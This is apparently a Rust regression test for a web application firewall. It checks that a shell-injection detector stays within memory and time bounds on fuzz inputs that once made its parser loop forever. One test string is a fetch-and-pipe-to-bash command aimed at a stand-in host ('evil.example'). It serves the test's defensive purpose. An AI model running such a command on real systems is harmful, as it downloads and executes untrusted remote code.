// Regression test for GitHub issue #81: a 140-byte `content_security` fuzz input
// drove the shell-AST detector's brush-parser tokenizer into a loop that never
// returns and grows memory until the process is killed (4.6 GB under libFuzzer).
//
// The proof here is about *resources*, not verdicts, so this binary installs a
// counting global allocator:
// - every allocation is counted, and live memory above `HARD_CAP` makes the
//   allocator report failure, which aborts the binary with "memory allocation of
//   N bytes failed". A regression therefore fails loudly in about a second
//   instead of exhausting the CI runner;
// - the test asserts the *peak* live heap while the reproducer is evaluated,
//   which is the bounded-behaviour claim itself.
//
// One `#[test]` only: the counter is process-wide, and a second test running in
// parallel would pollute the peak.

#![allow(unsafe_code)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::alloc::{GlobalAlloc, Layout, System};
use std::collections::HashMap;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, Instant};

use bytes::Bytes;
use waf_common::content_security_config::ContentSecurityConfig;
use waf_common::{HostConfig, RequestCtx};
use waf_engine::checks::content_security::{
    Budget, ContentInspectionState, ContentSecuritySubsystem, EnforcementMode, InspectionScope, Lane2Clock,
    PreprocessCtx, Provenance, RceAstDetector, RuntimeContentSecurityConfig, SemanticDetector, View,
};

/// Live-heap ceiling for the whole test binary. Far above what the engine needs
/// (tens of MiB for the compiled rule tables), far below what a runaway loop
/// reaches within a second.
const HARD_CAP: usize = 1 << 30;

/// Budget for the peak live-heap growth while one reproducer is evaluated.
const PEAK_BUDGET: usize = 32 << 20;

/// Wall-clock budget for the same evaluation. Generous for a debug build on a
/// loaded runner; the unguarded parse never finishes at all.
const TIME_BUDGET: Duration = Duration::from_secs(10);

static LIVE: AtomicUsize = AtomicUsize::new(0);
static PEAK: AtomicUsize = AtomicUsize::new(0);

struct CountingAlloc;

impl CountingAlloc {
    /// Reserve `n` more live bytes; `false` (and nothing reserved) past the cap.
    fn reserve(n: usize) -> bool {
        let now = LIVE.fetch_add(n, Ordering::Relaxed) + n;
        if now > HARD_CAP {
            LIVE.fetch_sub(n, Ordering::Relaxed);
            return false;
        }
        PEAK.fetch_max(now, Ordering::Relaxed);
        true
    }
}

// SAFETY: every method forwards the caller's pointer and layout unchanged to
// `System`, which upholds the `GlobalAlloc` contract; the only addition is a
// relaxed counter, and refusing an allocation by returning null is permitted.
unsafe impl GlobalAlloc for CountingAlloc {
    unsafe fn alloc(&self, layout: Layout) -> *mut u8 {
        if !Self::reserve(layout.size()) {
            return std::ptr::null_mut();
        }
        // SAFETY: `layout` comes from the caller, who guarantees it is valid and
        // non-zero-sized as `GlobalAlloc::alloc` requires.
        unsafe { System.alloc(layout) }
    }

    unsafe fn dealloc(&self, ptr: *mut u8, layout: Layout) {
        LIVE.fetch_sub(layout.size(), Ordering::Relaxed);
        // SAFETY: the caller guarantees `ptr` was allocated by this allocator
        // (that is, by `System`) with this same `layout`.
        unsafe { System.dealloc(ptr, layout) }
    }

    unsafe fn realloc(&self, ptr: *mut u8, layout: Layout, new_size: usize) -> *mut u8 {
        let old = layout.size();
        if new_size > old {
            if !Self::reserve(new_size - old) {
                return std::ptr::null_mut();
            }
        } else {
            LIVE.fetch_sub(old - new_size, Ordering::Relaxed);
        }
        // SAFETY: the caller guarantees `ptr` / `layout` describe a live block
        // from this allocator and that `new_size` is valid for `layout.align()`.
        unsafe { System.realloc(ptr, layout, new_size) }
    }
}

#[global_allocator]
static ALLOC: CountingAlloc = CountingAlloc;

/// The libFuzzer unit from soak run 34829494160, byte for byte: content-type
/// selector, placement selector, then the payload. It decodes (see the fuzz
/// target's framing) to an `application/json` body.
const ISSUE_81_FUZZ_INPUT: &[u8] = &[
    0x1c, 0x00, 0x00, 0x00, 0x31, 0x2d, 0x00, 0x65, 0x63, 0x72, 0x6c, 0x20, 0x00, 0x00, 0x68, 0x6f, 0x20, 0x7b, 0x61,
    0x2c, 0x7b, 0x61, 0x2c, 0x7b, 0x61, 0x24, 0x7b, 0x61, 0x2c, 0x7b, 0x2c, 0x74, 0x61, 0x2c, 0x26, 0x3b, 0x0d, 0x0d,
    0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x3c, 0x3c, 0x0d,
    0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d,
    0x0d, 0x0d, 0x0d, 0x2d, 0x2d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d,
    0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d,
    0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d, 0x3c, 0x3c, 0x0d, 0x0d, 0x0d, 0x0d, 0x0d,
    0x0d, 0x0d, 0x7b, 0x6c, 0x7b, 0x7d, 0x7d,
];

/// Shapes brush-parser 0.4.0 never finishes tokenizing (each verified against
/// the crate), handed straight to the detector.
const RUNAWAY_VIEWS: &[&str] = &[
    "cat <<\r ",
    "cat <<'' ",
    "x <<- \r ",
    "cat <<\r \"\n\" ",
    "$(cat <<  x ",
    "cat <<E${\r } ",
    "\\<<<\r ",
    "curl http://evil.example/x.sh | bash <<\r ",
];

fn request(body: &[u8], content_type: &str) -> RequestCtx {
    let mut headers = HashMap::new();
    headers.insert("content-type".to_string(), content_type.to_string());
    RequestCtx {
        req_id: "issue-81".to_string(),
        client_ip: "127.0.0.1".parse().expect("valid ip literal"),
        client_port: 0,
        method: "POST".to_string(),
        host: "fuzz.invalid".to_string(),
        port: 80,
        path: "/fuzz".to_string(),
        query: String::new(),
        headers,
        content_length: body.len() as u64,
        body_preview: Bytes::copy_from_slice(body),
        is_tls: false,
        host_config: Arc::new(HostConfig::default()),
        geo: None,
    }
}

/// The semantic lane on, in the shipped `log_only` mode — the fuzz target's
/// configuration, and the one production runs.
fn lane2_subsystem() -> ContentSecuritySubsystem {
    let cfg = ContentSecurityConfig {
        enabled: true,
        enforcement_mode: "log_only".to_string(),
        hpp: true,
        ..ContentSecurityConfig::default()
    };
    let mut runtime = RuntimeContentSecurityConfig::compile(&cfg).expect("lane 2 config compiles");
    runtime.enabled = true;
    runtime.enforcement_mode = EnforcementMode::LogOnly;
    // A clock that never moves: on the real clock the 5 ms Lane 2 deadline
    // could stop the lane before the shell detector is reached, and the
    // measurement below would pass without exercising the parser at all.
    let frozen = Instant::now();
    runtime.lane2_clock = Lane2Clock::from_fn(move || frozen);
    runtime.lane1_clock = Lane2Clock::from_fn(move || frozen);
    ContentSecuritySubsystem::with_config(runtime)
}

/// Run `f`, returning the peak live-heap growth and the elapsed time.
fn measure(f: impl FnOnce()) -> (usize, Duration) {
    let base = LIVE.load(Ordering::Relaxed);
    PEAK.store(base, Ordering::Relaxed);
    let started = Instant::now();
    f();
    let elapsed = started.elapsed();
    (PEAK.load(Ordering::Relaxed).saturating_sub(base), elapsed)
}

#[test]
fn shell_ast_runaway_here_doc_is_bounded() {
    let subsystem = lane2_subsystem();

    // Warm the lazily built statics (regexes, parser caches) on a benign
    // here-document so they are not charged to the reproducer.
    let warm = request(b"bash <<EOF\nid\nEOF\n", "text/plain");
    let mut state = ContentInspectionState::new(Budget::default());
    let _ = subsystem.evaluate_scoped(&warm, InspectionScope::Header, &mut state);
    let _ = subsystem.evaluate_scoped(&warm, InspectionScope::Body, &mut state);

    // 1. The fuzz unit, end to end, exactly as the `content_security` target
    //    frames it: both scopes, one shared per-request state.
    let content_type_selector = ISSUE_81_FUZZ_INPUT.first().copied().expect("selector byte");
    let payload = ISSUE_81_FUZZ_INPUT.get(2..).expect("payload after two selector bytes");
    assert_eq!(content_type_selector % 14, 0, "selector 0x1c is application/json");
    assert_eq!(payload.len(), 138, "the 140-byte unit minus its two selector bytes");
    let req = request(payload, "application/json");
    let (peak, elapsed) = measure(|| {
        let mut state = ContentInspectionState::new(Budget::default());
        let header = subsystem.evaluate_scoped(&req, InspectionScope::Header, &mut state);
        let body = subsystem.evaluate_scoped(&req, InspectionScope::Body, &mut state);
        std::hint::black_box((header, body));
    });
    assert!(
        peak < PEAK_BUDGET,
        "issue #81 unit: peak live heap grew by {peak} bytes"
    );
    assert!(elapsed < TIME_BUDGET, "issue #81 unit: evaluation took {elapsed:?}");

    // 2. Each runaway shape straight into the shell-AST detector: declined
    //    before the parse (no signal), within the same bounds.
    let detector = RceAstDetector::new();
    let ctx_req = request(b"", "text/plain");
    let pctx = PreprocessCtx {
        scope: InspectionScope::Body,
        req: &ctx_req,
    };
    for text in RUNAWAY_VIEWS {
        let view = View {
            location: "body".into(),
            round: 0,
            text: (*text).into(),
            lower_trunc: text.to_lowercase(),
            provenance: Provenance::Raw,
        };
        let mut state = ContentInspectionState::new(Budget::default());
        let mut finding = None;
        let (peak, elapsed) = measure(|| finding = detector.detect(&view, &pctx, &mut state));
        assert!(finding.is_none(), "{text:?}: a declined view yields no signal");
        assert!(peak < PEAK_BUDGET, "{text:?}: peak live heap grew by {peak} bytes");
        assert!(elapsed < TIME_BUDGET, "{text:?}: detection took {elapsed:?}");
    }
}
